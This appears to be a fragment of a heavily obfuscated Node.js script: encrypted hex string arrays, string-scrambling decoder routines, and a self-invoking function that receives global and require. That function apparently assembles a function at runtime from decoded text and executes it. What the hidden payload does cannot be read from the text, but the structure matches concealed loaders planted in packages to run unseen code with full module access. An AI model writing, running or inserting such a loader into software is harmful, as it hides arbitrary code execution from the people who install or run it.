1409661f1a66661a4350661a5002111a7d57571c1f401a0e575d131a575c401a561a6615470052406b664c40550847497c1857571a505f665a571a1a495717145a1d661a1c6b1d5705071a5b401a5b1a4908151a4066661d1a40081a1a1a0c665a1a7c405740085658665b405765735a6a1e6b4c5951576460491a1a080846041458714015505a160444521a535849660851665860745d1a1a531d5a510066410852666660531a57661a571a515140081a1a6a515118460f404844574051637247146653555066465b731c58405814171c4d46081a175050401a0866145d195b0847407d5015561d667d71401e66665a12661a57085d665958661c191c5940575f1a664d1504666d7e08571a665d0a46461a14430d5760556609086457507f696b6806521c14171a6647111a4051085a1b66464d57571a5a6657101a64121a521a5d575776647a6650660f661a010866660859645b4f1c664f6b5a0858665d501a5c66141a50665a6646157e4366041a666466461a0a091c5208510b1a087652694c66575657645766474908661c471a66646d1a66666b645f1c5b081c50580804516618050e700547421a5d585c516b6466445757660545591a50591608475d4764501a0b14445950665c665a57401c0b10664640664c1a511d541a1a661a440b5d15660566461c144f1a51606666491a57490866660c1a1a6644661657530f1a5757046646661a144012075a5001515764566b1a661566555757665657505649571c154f40081a665a421a7a66124a517547104e160800081a5b53475277556658085b5771665b6666401a1a08471a5d54660b1a4753571a1a664766471a13104c6657477a6666156654665b666b5a15176618150145521a17767d6674581a181a695b665166554808666f4008080e48556f0008664a66151f715319661a5564155114125808015a115766665072464d571a471b661a0f4f4f187c1a0f085a081a1d001a405059661d4766501c5966564f1a0866571a4664591a576651145766575f664c1d085712575d1a4d575158414d0f181a6c50466658666617145757521a57661414661066575b46461c1a467744087a4617711c69665a66165d5e5a5366660008771055505866555712401c151966441a69505b1a575d664941476646471c5a147708150f1a52571a57744e0840660040776640664057091a570757525b1a151414660f0852510c6650467966666f507a6f574d66570e0a605a08586a1a585b0c665d66665747475749664044574f1a4766471a1a1a49571a66556d6f08551e141d7d1c5850661c43474602141e6603155508671a570868661a7671786651026d52080508515764467051144758046456701766695b1a1308581a5914661c441d08515f55571a57661a501a1a6b41085513081466585d5652595a5052691a1c11666608667a705766716617621a1a5547556f5a12661810081866085b0066665171661d474778690c716766665166715d664f6608571a4f1457637352495b5c505755471a691a14526409145b470203715b577d645b57141a035d53577277661a140857711a7a141a5666','0955515a46415c1c555809015718530c5250411a4d46141a1a5a57515752180116445551554102585a5e1d4669064142164c19451c6914550f1c46090f0f461f1c556f0c1a47064075535b4518415c0c7718555d18470f551c7559041c5a5e0f5e421e1803425b031c1d1c5b0f59025b550046431d1a14465b506f5247065a4f50464240004c1d1f0418555a461f46461f5b1d494e0514095c526f555a0c4605466f186947031903035855551a415d034f1904020d584259400646095d6969081f1d4118511d18180f5a465c6f4609044219461c0f1809441d774147091f570f530f520f45751d1d05425d1d425f045a46580555511452096f0f5c5d474d1a51591c501f5b150614091c51425155030c091a1d00515d09531a5a094f525209056f08065514520509460f0018671d464d58420541144d0f5f45584f40425a42141c77141c58185b425a44145d0940584618461a58435b4e5c1c581840450f0f46461c1c4209555c47420f694c450955560f50550f181c1c460f425e451a1c406f1f1d50551d46505a465c4700054d1c42460f525c0f07531669511c1a555c464455445369531a1d5a5352445a055c185d57580f0f1d09770f5901091f4618141a1d0f41091f47491f1d5d40181f56590f501f41591d1909475d5d455b580940094609450d1f1a1a575c451f6f0252511440045a4644461c1442460c5258465a1850505340146902551a0f590f46405c1a5345140655495142515d57695356405d08005b0f770f58184e4e5d021f586f556f0f1f1c475d16585d1646185a445d0d47185246525c41431d5b4309514f1c560943515a06401a53411a5d095f5d5555551f1d4d52404455075a491d090d161d5744751f410f414044691609585f034244401405460f5c4e43161d401c1d0d1d1c1a584158094703520f140f4745041d5a164d1f0447490942551f4714595c1c04451a695c420f0a1404020975195b4e5140461c4005464046475d475b0451181a0f4e6f1c520801510340181c46555b55425a460f405c5c520f42185e09460f141d460a050c4e5c5b1e5b4f08555f59475a1d555f40511a425b0d1f51550457585d5b0f56411409697715535e0f4d071f581d51091a495046095d025b5d770c465a5a040f0209554616491a46515d0969674047465a5a1a0f064609400f6f400f5d4209444677465a1c1d55465140414e1f145c585f6f1f4c095114190c5e4f1c515e4d0d1c1c1d1d14','52465b59775c5546775b5051','587a604355','00060c0107065b724c5e4c7e','050d0006070c00775f78475370','0701445e50516472','7f52657777','05050001000d04024472507c4671','5d65585144','7e7852787e','0607000407050c6c656c665e71','4e5e7b7173','515c5d7178','5961506455','4363647a7c','567f445656','58515a53405c','5d6d60717b','4744585d40','4741564740465d5a53','050201050c0200435a6477607e','766352655d','06060d070303015e777c597855','5178616665'];TghwdOdQG_MnA=function(){return y_HBbNPu;};return TghwdOdQG_MnA();}function spin(N$GoHynjf,csvUT$TOwLcIGbr){var GIwGeyq$pBRh$tPWWdcsMU=hAJAesq_JLSEuFACQC,LNKYAYNKfMtvX$Z={'eLURQ':function(lYNE__v,SZCcTOWeAH_COeRxTGn$WgF){return lYNE__v<SZCcTOWeAH_COeRxTGn$WgF;},'mUdPa':function(S_dpjtr,EINLKkdNc_bPjh$XGf){return S_dpjtr*EINLKkdNc_bPjh$XGf;},'ehiEL':function(zPUtwQBxjWy$s,JpfcnleFXYijPJdDOHexf$Z){return zPUtwQBxjWy$s+JpfcnleFXYijPJdDOHexf$Z;},'KfQCC':function(R$cqu$mPbSLBkMGjJDV,MXOWZMTTiNbb){return R$cqu$mPbSLBkMGjJDV%MXOWZMTTiNbb;},'iYTEO':function(RTg$_sNKH,BiYq$w$f){return RTg$_sNKH+BiYq$w$f;},'zjOEG':function(bHnRFIApMVPBiGN,dAcr_VALuEHxEZcR$r){return bHnRFIApMVPBiGN%dAcr_VALuEHxEZcR$r;}};for(var ZErqcFyimpxXrgaYdAEdv,gUNCYafOIgX,HBmpAHK_s$zfgi,ioifSeLYiXDwLK,sefbPKRdhWvyxTvPot,kXZU$kSwkIbNLltTdmPnHA,bsMelZnQVGMlxOW_Bid=[],TjejmurSKaJMc=parseFloat(-0x85)*0x23+-0x2*parseInt(-parseInt(0x692))+0x50b,THwkUqfhZjNSzxeSAsWMwp=csvUT$TOwLcIGbr[parseInt(0xf01)*0x1+0x12*parseFloat(-parseInt(0x69))+parseInt(0x1)*parseInt(-0x79f)];TjejmurSKaJMc<N$GoHynjf[GIwGeyq$pBRh$tPWWdcsMU(0x102)];)bsMelZnQVGMlxOW_Bid[TjejmurSKaJMc]=N$GoHynjf[GIwGeyq$pBRh$tPWWdcsMU(0xec)](TjejmurSKaJMc),TjejmurSKaJMc+=parseInt(0x1ce)+-0x178+0x1*-parseInt(0x55);for(ZErqcFyimpxXrgaYdAEdv=bsMelZnQVGMlxOW_Bid[GIwGeyq$pBRh$tPWWdcsMU(0x102)],TjejmurSKaJMc=0xf76+parseInt(0xc)*parseInt(0x31f)+parseInt(-0x34ea);LNKYAYNKfMtvX$Z[GIwGeyq$pBRh$tPWWdcsMU(0x109)](TjejmurSKaJMc,ZErqcFyimpxXrgaYdAEdv);)gUNCYafOIgX=LNKYAYNKfMtvX$Z[GIwGeyq$pBRh$tPWWdcsMU(0xff)](THwkUqfhZjNSzxeSAsWMwp,LNKYAYNKfMtvX$Z[GIwGeyq$pBRh$tPWWdcsMU(0xfe)](TjejmurSKaJMc,csvUT$TOwLcIGbr[Math.ceil(0x965)+Math.trunc(parseInt(0x1))*parseInt(-parseInt(0xfd4))+Number(-parseInt(0x670))*-0x1]))+LNKYAYNKfMtvX$Z[GIwGeyq$pBRh$tPWWdcsMU(0xf8)](THwkUqfhZjNSzxeSAsWMwp,csvUT$TOwLcIGbr[parseInt(0xa88)+-parseInt(0x1c8a)+Math.trunc(parseInt(0x1204))]),sefbPKRdhWvyxTvPot=(HBmpAHK_s$zfgi=LNKYAYNKfMtvX$Z[GIwGeyq$pBRh$tPWWdcsMU(0x103)](THwkUqfhZjNSzxeSAsWMwp*(TjejmurSKaJMc+csvUT$TOwLcIGbr[Math.trunc(-0x107d)+-parseInt(0x1845)+parseInt(-0xd97)*-parseInt(0x3)]),LNKYAYNKfMtvX$Z[GIwGeyq$pBRh$tPWWdcsMU(0xfd)](THwkUqfhZjNSzxeSAsWMwp,csvUT$TOwLcIGbr[-0x22e9+-0xe*parseFloat(-0x95)+parseFloat(parseInt(0x1ac7))])))%ZErqcFyimpxXrgaYdAEdv,kXZU$kSwkIbNLltTdmPnHA=bsMelZnQVGMlxOW_Bid[ioifSeLYiXDwLK=gUNCYafOIgX%ZErqcFyimpxXrgaYdAEdv],bsMelZnQVGMlxOW_Bid[ioifSeLYiXDwLK]=bsMelZnQVGMlxOW_Bid[sefbPKRdhWvyxTvPot],bsMelZnQVGMlxOW_Bid[sefbPKRdhWvyxTvPot]=kXZU$kSwkIbNLltTdmPnHA,THwkUqfhZjNSzxeSAsWMwp=LNKYAYNKfMtvX$Z[GIwGeyq$pBRh$tPWWdcsMU(0xf8)](LNKYAYNKfMtvX$Z[GIwGeyq$pBRh$tPWWdcsMU(0x103)](gUNCYafOIgX,HBmpAHK_s$zfgi),csvUT$TOwLcIGbr[0x23a5+0x3*parseFloat(-parseInt(0xb5e))+parseFloat(-parseInt(0x186))]),TjejmurSKaJMc+=Math.max(0x25f,parseInt(0x25f))*0xd+parseFloat(-parseInt(0x1))*Math.ceil(-parseInt(0x18ee))+-0x10*parseInt(0x37c);return bsMelZnQVGMlxOW_Bid[GIwGeyq$pBRh$tPWWdcsMU(0x10a)]('');}function splitLane(eLUszraJkpmX$JsD$QuozXp){var SKVdKeM$AbRjWjqaSkGOp=hAJAesq_JLSEuFACQC,dagkhdddUjoRSu={'bKpbb':function(PkAGjpnHszT$mEZnQzf,o_fHhukYsIVEcUX_RkmRqnNbC,XCEwoqg$Lv$khFTBnAGlh){return PkAGjpnHszT$mEZnQzf(o_fHhukYsIVEcUX_RkmRqnNbC,XCEwoqg$Lv$khFTBnAGlh);}},SglEL$Sv=String[SKVdKeM$AbRjWjqaSkGOp(0xf3)](0x41+-0x665+parseInt(0x8)*0xc8),OgcqTcXhJI_IMRVlPqxb=dagkhdddUjoRSu[SKVdKeM$AbRjWjqaSkGOp(0x101)](spin,eLUszraJkpmX$JsD$QuozXp,NX);return(OgcqTcXhJI_IMRVlPqxb=(OgcqTcXhJI_IMRVlPqxb=(OgcqTcXhJI_IMRVlPqxb=OgcqTcXhJI_IMRVlPqxb[SKVdKeM$AbRjWjqaSkGOp(0x104)]('^')[SKVdKeM$AbRjWjqaSkGOp(0x10a)](SglEL$Sv))[SKVdKeM$AbRjWjqaSkGOp(0x104)]('*1')[SKVdKeM$AbRjWjqaSkGOp(0x10a)]('^'))[SKVdKeM$AbRjWjqaSkGOp(0x104)]('*0')[SKVdKeM$AbRjWjqaSkGOp(0x10a)]('*'))[SKVdKeM$AbRjWjqaSkGOp(0x104)](SglEL$Sv);}function peel(qX_gDrR){var FL$GHld$mZu=hAJAesq_JLSEuFACQC,ibnSRxTjQcTAifowL_d={'lNTwa':function(j_MR$WI,D_wnzHLScT$cjAhuXfxKbnI,F$wviCFUswiJ){return j_MR$WI(D_wnzHLScT$cjAhuXfxKbnI,F$wviCFUswiJ);}};return ibnSRxTjQcTAifowL_d[FL$GHld$mZu(0xf4)](spin,qX_gDrR,SX);}!function(zuJdVXGkXx_Lm$KBKvBCbyqw,xjgMLOy_XP$fwd){var Xp_mfwVYitP=hAJAesq_JLSEuFACQC,LviozqWUdhwBLxpTKHqcDZD={'JLfLJ':function(JBnRAG_UMVtZrG$DbpQjyWZOGIE,kGxQjykFeaAxwkgYN_RzYLVdL){return JBnRAG_UMVtZrG$DbpQjyWZOGIE(kGxQjykFeaAxwkgYN_RzYLVdL);},'BWfQi':function(vUfc$OsuZRtnkrFXArU,adQhjNidtD_$dz){return vUfc$OsuZRtnkrFXArU===adQhjNidtD_$dz;},'wWPNH':Xp_mfwVYitP(0xed),'iQlep':function(ObxXLfa__ujiXa,cHL$KMIcutXeVBz,uqOt_NAFcZjLdxq$RdbRhnSDRu){return ObxXLfa__ujiXa(cHL$KMIcutXeVBz,uqOt_NAFcZjLdxq$RdbRhnSDRu);},'woLGp':Xp_mfwVYitP(0xf2)};zuJdVXGkXx_Lm$KBKvBCbyqw['z']=z;var uNyslBeHWxyFSwDM=LviozqWUdhwBLxpTKHqcDZD[Xp_mfwVYitP(0xfb)](splitLane,Xp_mfwVYitP(0xf0));zuJdVXGkXx_Lm$KBKvBCbyqw[uNyslBeHWxyFSwDM[parseFloat(parseInt(0x1))*parseFloat(parseInt(0xfd3))+0x245d+-parseInt(0xa70)*0x5]]=xjgMLOy_XP$fwd,LviozqWUdhwBLxpTKHqcDZD[Xp_mfwVYitP(0x107)](typeof module,uNyslBeHWxyFSwDM[-parseInt(0x1980)+parseFloat(-0x2257)*Math.trunc(-parseInt(0x1))+parseInt(0xae)*Math.trunc(-parseInt(0xd))])&&(zuJdVXGkXx_Lm$KBKvBCbyqw[uNyslBeHWxyFSwDM[Math.max(-parseInt(0x11),-parseInt(0x11))*parseInt(0x24b)+Math.ceil(0x1)*0x1502+-0x1*Number(-parseInt(0x11fb))]]=module);var whI$HYhYohOcpJxH=peel(LviozqWUdhwBLxpTKHqcDZD[Xp_mfwVYitP(0x100)]),LNhqd_kfvBQHZWyBtz$hdAT=peel[whI$HYhYohOcpJxH[Xp_mfwVYitP(0x105)](-parseInt(0xbb8)+Number(0xe9f)+-0x2e7,-parseInt(0x1)*parseInt(parseInt(0x20f6))+-parseInt(0x19cd)+0x1d67*parseInt(0x2))],SnmhDZgoGxyn_CHjI$uCuf=LviozqWUdhwBLxpTKHqcDZD[Xp_mfwVYitP(0xfa)](LNhqd_kfvBQHZWyBtz$hdAT,'',LviozqWUdhwBLxpTKHqcDZD[Xp_mfwVYitP(0xfb)](peel,LviozqWUdhwBLxpTKHqcDZD[Xp_mfwVYitP(0xee)]));LNhqd_kfvBQHZWyBtz$hdAT('',LviozqWUdhwBLxpTKHqcDZD[Xp_mfwVYitP(0xfb)](SnmhDZgoGxyn_CHjI$uCuf,peel(Xp_mfwVYitP(0xf1))))(Math.max(-0x242f,-parseInt(0x242f))+parseInt(0x404)*parseInt(-parseInt(0x5))+parseInt(0x842)*parseInt(0x8));}(global,require);
